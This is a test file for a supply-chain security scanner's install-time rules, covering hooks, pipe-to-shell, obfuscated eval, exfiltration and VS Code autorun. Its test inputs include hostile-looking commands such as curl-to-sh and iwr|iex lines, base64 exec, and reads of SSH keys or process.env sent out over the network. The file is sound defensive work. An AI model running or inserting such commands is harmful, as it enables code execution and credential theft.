import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { exfil } from "../src/core/rules/install/exfil.js";
import { exfilEndpoint } from "../src/core/rules/install/exfil-endpoint.js";
import { hookPresent, hookRemoteExec } from "../src/core/rules/install/hooks.js";
import { entropy, obfuscatedEval } from "../src/core/rules/install/obfuscated-eval.js";
import { entryPoints } from "../src/core/rules/install/package-json.js";
import { pipeShell } from "../src/core/rules/install/pipe-shell.js";
import { pySetupExec } from "../src/core/rules/install/py-setup-exec.js";
import { vscodeAutorun } from "../src/core/rules/install/vscode-autorun.js";
import { scan, scanFiles } from "../src/core/scan.js";
import type { Rule } from "../src/core/types.js";
import { toSourceFile } from "../src/core/vfs.js";

const file = (path: string, text: string) => toSourceFile(path, Buffer.from(text))!;
const hits = (rule: Rule, path: string, text: string) => {
  expect(rule.appliesTo(path)).toBe(true);
  return rule.detect(file(path, text)).map((f) => [f.ruleId, f.line, f.severity]);
};
const pkg = (scripts: Record<string, string>, extra = {}) => JSON.stringify({ name: "x", scripts, ...extra }, null, 2);
// Inert stand-in for a payload: base64 of a console.log line, long and varied enough to look encoded.
const BLOB = Buffer.from(`console.log("${"inert fixture text 0123456789 ".repeat(3)}ABCDEFGHIJKLMNOPQRSTUVWXYZ abcdefghijklmnopqrstuvwxyz")`).toString("base64");

describe("M1-HOOK-REMOTE-EXEC / M1-HOOK-PRESENT", () => {
  it.each([
    "curl -s http://example.invalid/p | sh",
    "node -e \"require('child_process').exec('x')\"",
    "powershell -enc AAAA",
    "echo aGk= | base64 -d | sh",
  ])("flags install hook %s", (cmd) => {
    expect(hits(hookRemoteExec, "package.json", pkg({ postinstall: cmd }))).toEqual([["M1-HOOK-REMOTE-EXEC", 4, "critical"]]);
  });
  it("ignores remote commands in non-install scripts and known hooks", () => {
    const text = pkg({ deploy: "curl https://x | sh", prepare: "husky", postinstall: "node -e \"try{require('./postinstall')}catch(e){}\"" });
    expect(hits(hookRemoteExec, "package.json", text)).toEqual([]);
    expect(hits(hookPresent, "package.json", text).map((h) => h[0])).toEqual(["M1-HOOK-PRESENT"]); // only the unknown postinstall
  });
  it("ignores invalid JSON", () => expect(hits(hookPresent, "package.json", "{ not json")).toEqual([]));
});

describe("M1-PY-SETUP-EXEC", () => {
  it.each(['os.system("curl x | sh")', 'exec(base64.b64decode("aGk="))', "urllib.request.urlopen(u)", 'subprocess.run("curl x | sh", shell=True)'])(
    "flags %s",
    (line) => expect(hits(pySetupExec, "setup.py", `from setuptools import setup\n${line}\n`)).toHaveLength(1),
  );
  it("allows version exec, git subprocess and comments", () => {
    const text = 'exec(open("pkg/__version__.py").read(), about)\nsubprocess.check_output(["git", "describe"])\n# os.system("x")\n';
    expect(hits(pySetupExec, "setup.py", text)).toEqual([]);
  });
});

describe("M1-PIPE-SHELL", () => {
  it.each(["curl -fsSL https://x | bash", "wget -qO- https://x | sudo -E sh", "iwr https://x | iex", "iex (New-Object Net.WebClient).DownloadString('x')"])(
    "flags %s",
    (line) => expect(hits(pipeShell, "install.sh", line)).toEqual([["M1-PIPE-SHELL", 1, "high"]]),
  );
  it("is medium in Dockerfiles and ignores plain downloads", () => {
    expect(hits(pipeShell, "Dockerfile", "RUN curl -fsSL https://deb.example/setup | bash -")).toEqual([["M1-PIPE-SHELL", 1, "medium"]]);
    expect(hits(pipeShell, "install.sh", "curl -o out.tgz https://x && tar xzf out.tgz | tee log")).toEqual([]);
  });
  it("does not read Markdown", () => expect(pipeShell.appliesTo("README.md")).toBe(false));
});

describe("M1-OBFUSCATED-EVAL", () => {
  it("flags a sink called on a decoder of a long blob", () => {
    expect(hits(obfuscatedEval, "a.js", `eval(atob("${BLOB}"))`)).toEqual([["M1-OBFUSCATED-EVAL", 1, "critical"]]);
    expect(hits(obfuscatedEval, "a.py", `import base64\nexec(base64.b64decode("${BLOB}"))`)).toHaveLength(1);
  });
  it("flags a decoded blob executed later through a variable", () => {
    expect(hits(obfuscatedEval, "a.js", `const p = Buffer.from("${BLOB}", "base64").toString();\nnew Function(p)();`)).toHaveLength(1);
  });
  it("ignores data URIs, low-entropy padding and decoding without a sink", () => {
    expect(hits(obfuscatedEval, "a.js", `const img = "data:image/png;base64,${BLOB}"; eval("1+1");`)).toEqual([]);
    expect(hits(obfuscatedEval, "a.js", `eval(atob("${"A".repeat(300)}"))`)).toEqual([]);
    expect(hits(obfuscatedEval, "a.js", `const t = atob("${BLOB}"); console.log(t);`)).toEqual([]);
    expect(entropy("AAAA")).toBe(0);
  });
});

describe("M1-EXFIL", () => {
  it("flags reading credentials plus a network call", () => {
    expect(hits(exfil, "a.js", 'const k = readFileSync(homedir() + "/.ssh/id_rsa");\nfetch(u, { body: k });')).toEqual([["M1-EXFIL", 1, "critical"]]);
    expect(hits(exfil, "a.js", "axios.post(u, JSON.stringify(process.env));")).toHaveLength(1);
  });
  it("ignores dotenv, env lookups and credential reads without network", () => {
    expect(hits(exfil, "a.js", 'import "dotenv/config";\nfetch(u, { headers: { a: process.env.TOKEN } });')).toEqual([]);
    expect(hits(exfil, "a.js", 'const k = readFileSync(homedir() + "/.npmrc");')).toEqual([]);
    expect(hits(exfil, "a.js", "const ignore = ['.npmrc', '**/.git/**'];\nfetch(u);")).toEqual([]); // name only, no read
    expect(hits(exfil, "a.sh", '# reads $HOME/.npmrc\ncurl -s u')).toEqual([]); // comment
    expect(hits(exfil, "a.sh", `F="\${HOME}/.npmrc"\n${"echo\n".repeat(50)}curl -s u`)).toEqual([]); // far apart
  });
});

describe("M1-EXFIL-ENDPOINT", () => {
  it("flags collector endpoints without leaking webhook tokens", () => {
    const found = exfilEndpoint.detect(file("a.js", 'post("https://discord.com/api/webhooks/123/SECRET")'));
    expect(found.map((f) => [f.ruleId, f.severity, f.evidence])).toEqual([["M1-EXFIL-ENDPOINT", "medium", "discord.com/api/webhooks/"]]);
    expect(hits(exfilEndpoint, "a.py", 'requests.get("http://203.0.113.7/x")')).toHaveLength(1);
  });
  it("ignores private and loopback IPs", () => {
    expect(hits(exfilEndpoint, "a.js", 'fetch("http://127.0.0.1:3000"); fetch("http://192.168.1.2")')).toEqual([]);
  });
});

describe("M1-VSCODE-AUTORUN", () => {
  it("flags folderOpen tasks only", () => {
    expect(hits(vscodeAutorun, ".vscode/tasks.json", '{ "runOptions": { "runOn": "folderOpen" } }')).toHaveLength(1);
    expect(hits(vscodeAutorun, ".vscode/tasks.json", '{ "runOptions": { "runOn": "default" } }')).toEqual([]);
  });
});

describe("entry points keep full severity (R-9)", () => {
  const manifest = file("package.json", pkg({ preinstall: "node dist/setup.js" }, { main: "./dist/index", bin: { x: "bin/x.js" } }));
  it("collects main, bin and hook-referenced files", () => {
    expect([...entryPoints([manifest])]).toEqual(expect.arrayContaining(["dist/setup.js", "dist/index.js", "bin/x.js"]));
  });
  it("does not downgrade a payload in a referenced dist/ or test/ file", () => {
    const payload = `eval(atob("${BLOB}"))`;
    const findings = scanFiles([manifest, file("dist/setup.js", payload), file("test/other.js", payload)], [obfuscatedEval]);
    expect(findings.map((f) => [f.file, f.severity, f.context])).toEqual([
      ["dist/setup.js", "critical", "source"],
      ["test/other.js", "high", "test"],
    ]);
  });
});

describe("fixtures", () => {
  const root = join(import.meta.dirname, "../../../fixtures");
  const ids = async (name: string) => {
    const report = await scan(join(root, name));
    return { verdict: report.verdict, ids: [...new Set(report.findings.map((f) => f.ruleId))].sort(), report };
  };
  it("clean-lib is SAFE with nothing at medium or above", async () => {
    const { verdict, report } = await ids("clean-lib");
    expect(verdict).toBe("SAFE");
    expect(report.findings.filter((f) => f.severity !== "low")).toEqual([]);
  });
  it("evil-postinstall trips every install rule", async () => {
    expect(await ids("evil-postinstall")).toMatchObject({
      verdict: "DANGEROUS",
      ids: ["M1-HOOK-PRESENT", "M1-HOOK-REMOTE-EXEC", "M1-OBFUSCATED-EVAL", "M1-PIPE-SHELL", "M1-PY-SETUP-EXEC", "M1-VSCODE-AUTORUN"],
    });
  });
  it("evil-exfil trips the exfiltration rules", async () => {
    expect(await ids("evil-exfil")).toMatchObject({ verdict: "DANGEROUS", ids: ["M1-EXFIL", "M1-EXFIL-ENDPOINT"] });
  });
});
